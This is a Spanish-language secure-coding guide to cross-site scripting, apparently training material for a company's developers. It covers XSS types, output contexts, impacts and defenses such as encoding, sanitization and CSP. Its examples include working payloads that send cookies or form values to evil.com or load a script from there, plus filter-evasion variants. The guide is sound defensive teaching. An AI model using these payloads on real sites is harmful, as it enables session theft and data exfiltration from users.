# Cross-Site Scripting (XSS)

## 1. ¿Qué es XSS y a quién ataca?

XSS es lo que pasa cuando una aplicación toma un dato que no controla (algo que escribió un usuario, un parámetro de la URL, un campo que vino de otra API) y lo devuelve en la página sin tratarlo, de modo que el navegador lo interpreta como código en lugar de como texto. El atacante no rompe el servidor: lo usa de vehículo para que su JavaScript llegue al navegador de otra persona.

Por eso la víctima real es **el usuario**. El servidor es el canal por donde viaja el ataque, y el que pierde la sesión, los datos o el dinero es quien abrió la página. Un XSS en el panel de un administrador es especialmente grave, porque el script corre con todos los permisos de ese administrador.

Se dice que el navegador "confía" en el script porque no tiene forma de distinguirlo. Para él, todo lo que llega desde `app.bitsion.com` es código de `app.bitsion.com`. La política del mismo origen (*Same-Origin Policy*) separa sitios distintos entre sí, pero el script inyectado no viene de otro sitio: viene adentro de la respuesta legítima. Entonces corre con los mismos privilegios que el código de la aplicación: lee el DOM, hace peticiones a la API con la sesión del usuario y accede a lo que esté guardado en `localStorage`.

## 2. Relación con OWASP A03:2021 y CWE-79

En el OWASP Top 10 2021, XSS dejó de tener categoría propia y quedó dentro de **A03:2021 – Injection**, junto con la inyección SQL, de comandos y LDAP. Tiene sentido, porque el mecanismo es el mismo en todas: un dato no confiable se mezcla con código, y el intérprete no sabe dónde termina uno y empieza el otro. En la inyección SQL el intérprete es el motor de base de datos. En XSS, es el navegador (el parser de HTML y el motor de JavaScript).

El identificador en el catálogo de debilidades es **CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')**. El nombre resume la causa: la aplicación no neutraliza el dato antes de meterlo en la página que genera.

Se la considera una inyección **del lado del cliente** porque el código inyectado nunca se ejecuta en el servidor. El servidor puede incluso no darse cuenta de nada: solo devuelve texto. La ejecución ocurre en el navegador de la víctima, y el daño también.

## 3. Reflejado, Almacenado y basado en DOM

| | Reflejado | Almacenado (Stored) | Basado en DOM |
|---|---|---|---|
| Dónde se produce la inyección | En la respuesta del servidor, que devuelve el dato de la request | En la respuesta del servidor, que devuelve un dato que tenía guardado | En el código JavaScript del cliente, que escribe el dato en el DOM |
| ¿El payload pasa por el servidor? | Sí, va y vuelve en la misma request | Sí, se guarda y se sirve a todos los que vean el dato | No necesariamente; si está en el `#fragmento` de la URL, nunca llega al servidor |
| Cómo llega a la víctima | Un link armado que la víctima tiene que abrir | Solo con visitar la página, sin hacer nada especial | Un link armado, igual que el reflejado |
| Alcance | Una víctima por link | Todos los que ven el dato | Una víctima por link |

### Reflejado

En el sistema de créditos de Bitsion hay un buscador de solicitudes: `GET /solicitudes/buscar?q=perez`. La página responde "Resultados para: perez" y arma ese texto concatenando el parámetro en el HTML. El atacante le manda a un operador de sucursal este link:

```
https://creditos.bitsion.com/solicitudes/buscar?q=<img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">
```

El operador lo abre, el servidor refleja el parámetro tal cual, y el script corre en su sesión. El payload vive en el link, no en la base de datos.

### Almacenado

En el gestor documental de Bitsion, cada documento tiene un campo "Observaciones" que ven todos los usuarios de la organización. Un usuario malicioso carga:

```html
Revisar firma <script src="https://evil.com/k.js"></script>
```

La API lo guarda en SQL Server sin problema (para la base es solo texto), y desde ese momento cada persona que abre el detalle del documento ejecuta el script. Nadie tiene que hacer clic en un link raro: alcanza con usar la aplicación normalmente. Es el más peligroso de los tres por su alcance.

### Basado en DOM

El portal de clientes tiene un componente Angular que muestra un mensaje de bienvenida tomado del fragmento de la URL: `https://portal.bitsion.com/#bienvenida=Juan`. El componente hace:

```typescript
const nombre = decodeURIComponent(location.hash.split('=')[1]);
this.el.nativeElement.innerHTML = `Hola ${nombre}`;
```

Con el link `https://portal.bitsion.com/#bienvenida=<img src=x onerror=alert(1)>`, el payload nunca viaja al servidor, porque el navegador no envía el fragmento. Los logs del servidor y el WAF no ven nada. Todo pasa en el JavaScript del cliente: la fuente es `location.hash` y el *sink* peligroso es `innerHTML`.

## 4. Contextos de salida

El mismo dato puede ser inofensivo en un lugar y peligroso en otro, porque cada contexto tiene su propia sintaxis y sus propios caracteres especiales. Por eso no existe un único escape que sirva para todo.

### Cuerpo HTML

El dato termina entre etiquetas, como texto:

```html
<p>Comentario: {{dato}}</p>
```

Payload:

```html
<img src=x onerror=alert(document.domain)>
```

Escape correcto: codificar `<`, `>`, `&`, `"` y `'` como entidades HTML.

### Atributo HTML

El dato termina dentro del valor de un atributo:

```html
<input type="text" value="{{dato}}">
```

Payload que cierra el atributo y agrega uno nuevo:

```
" autofocus onfocus="alert(1)
```

Queda `<input value="" autofocus onfocus="alert(1)">`. Si el atributo no tiene comillas, alcanza con un espacio para salir. Escape correcto: codificación de atributo, y siempre con el valor entre comillas.

### JavaScript

El dato termina dentro de un bloque de script:

```html
<script>
  var usuario = '{{dato}}';
</script>
```

Payload que cierra el string y ejecuta código:

```
'; alert(1); //
```

Otra variante es `</script><script>alert(1)</script>`, que funciona porque el parser de HTML corta el bloque en `</script>` sin importar el contexto de JavaScript. Escape correcto: codificación para JavaScript (`\xHH` o `\uHHHH`). Mejor todavía es no meter datos en scripts y pasarlos como JSON en un atributo `data-*`.

### URL

El dato termina en un `href` o `src`:

```html
<a href="{{dato}}">Ver perfil</a>
```

Payload:

```
javascript:alert(document.cookie)
```

El escape HTML no sirve acá, porque el payload no tiene ningún carácter especial de HTML. Hace falta validar el esquema y aceptar solo `https:` (o `http:`). Si el dato es solo un parámetro dentro de la URL, se codifica con `encodeURIComponent`.

### CSS

El dato termina en un atributo `style` o en una hoja de estilos:

```html
<div style="background: {{dato}}">
```

En navegadores modernos, la ejecución directa de JavaScript desde CSS ya no funciona (`expression()` era de Internet Explorer). Pero CSS sigue siendo útil para el atacante: con selectores de atributo y `url()` se pueden exfiltrar datos, como el valor de un campo, carácter por carácter:

```css
red; } input[name=csrf][value^="a"] { background: url(https://evil.com/?v=a)
```

Y con un `"` se puede salir del atributo `style` y volver al caso de atributo HTML. Escape correcto: codificación CSS, o mejor, aceptar solo valores de una lista cerrada (colores, clases predefinidas).

## 5. Impactos reales

El `alert(1)` es solo la prueba de que se puede ejecutar código. Con eso demostrado, el atacante puede hacer cualquier cosa que haga el usuario. Algunos ejemplos:

**Robo de sesión.** Si el token está en `localStorage` o en una cookie sin `HttpOnly`, una línea alcanza para mandarlo a un servidor del atacante, que después usa la cuenta desde su propia máquina, sin que la víctima esté conectada.

**Acciones en nombre de la víctima.** El script llama a la API desde la sesión de la víctima: crea un usuario administrador, cambia el mail de la cuenta (y después la recupera), aprueba un crédito o descarga todos los legajos. Para el servidor, son requests legítimas del usuario.

**Keylogging.** Un `addEventListener('keydown', ...)` sobre el documento captura todo lo que la víctima escribe a partir de ese momento: contraseñas que vuelve a ingresar, datos de tarjetas, mensajes.

**Phishing dentro del dominio legítimo.** El script reemplaza el contenido de la página por un formulario falso de "tu sesión expiró, volvé a ingresar". La víctima ve la URL correcta, el candado de HTTPS y el diseño de siempre, así que no tiene ninguna razón para desconfiar. Las credenciales van al atacante.

**Exfiltración de datos visibles.** Todo lo que el usuario ve en pantalla (listados de clientes, montos, datos personales) el script lo puede leer del DOM y enviar afuera. En una aplicación con datos personales, eso es un incidente bajo la Ley 25.326.

### ¿Por qué `HttpOnly` no elimina el riesgo?

`HttpOnly` impide que el script **lea** la cookie, pero no impide que la **use**. Cuando el script hace `fetch('/api/admin/usuarios', { method: 'POST', credentials: 'include', ... })`, el navegador adjunta la cookie de sesión automáticamente, como en cualquier request legítima. El atacante no necesita llevarse la cookie si puede operar directamente desde el navegador de la víctima.

`HttpOnly` cierra solo uno de los impactos de la lista, el robo de la sesión para usarla después. El resto (acciones, keylogging, phishing, exfiltración) sigue intacto mientras la víctima tenga la página abierta. Es una buena capa, pero no reemplaza prevenir el XSS.

## 6. ¿Por qué no sirve una lista negra que filtre `<script>`?

Porque `<script>` es apenas una de las decenas de formas de ejecutar JavaScript en un navegador, y la lista negra solo bloquea lo que alguien se acordó de poner en ella. El atacante tiene que encontrar una sola forma que no esté en la lista. Además, los navegadores son muy tolerantes con el HTML mal formado, y eso multiplica las variantes.

Dos payloads que no usan `<script>`:

```html
<img src=x onerror=alert(document.cookie)>
```

```html
<svg onload=alert(1)>
```

Y otros que también se cuelan con facilidad:

```html
<a href="javascript:alert(1)">Ver detalle</a>
<details open ontoggle=alert(1)>
<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">
```

El último es interesante: el `<script>` está codificado como entidades HTML, así que el filtro no lo encuentra, pero el navegador lo decodifica al interpretar el atributo `srcdoc`.

También hay trucos para eludir el propio filtro de `<script>`: mayúsculas mezcladas (`<ScRiPt>`), etiquetas anidadas para que el filtro, al borrar, arme una nueva (`<scr<script>ipt>`), o codificaciones dobles si la aplicación decodifica más de una vez.

La defensa correcta va por otro lado:

- **Codificar la salida según el contexto** donde termina el dato. En Angular y React esto viene por defecto con la interpolación (`{{ }}` y `{}`). Hay que evitar `innerHTML`, `bypassSecurityTrust*` y `dangerouslySetInnerHTML`.
- **Lista blanca, no lista negra**, cuando hay que aceptar HTML (por ejemplo, un editor de texto enriquecido): una biblioteca de sanitización como DOMPurify o HtmlSanitizer en .NET, que deja pasar solo las etiquetas y atributos conocidos como seguros.
- **Content Security Policy** como segunda capa: una CSP sin `unsafe-inline` y con *nonces* impide que corran los scripts inyectados aunque se cuele uno.
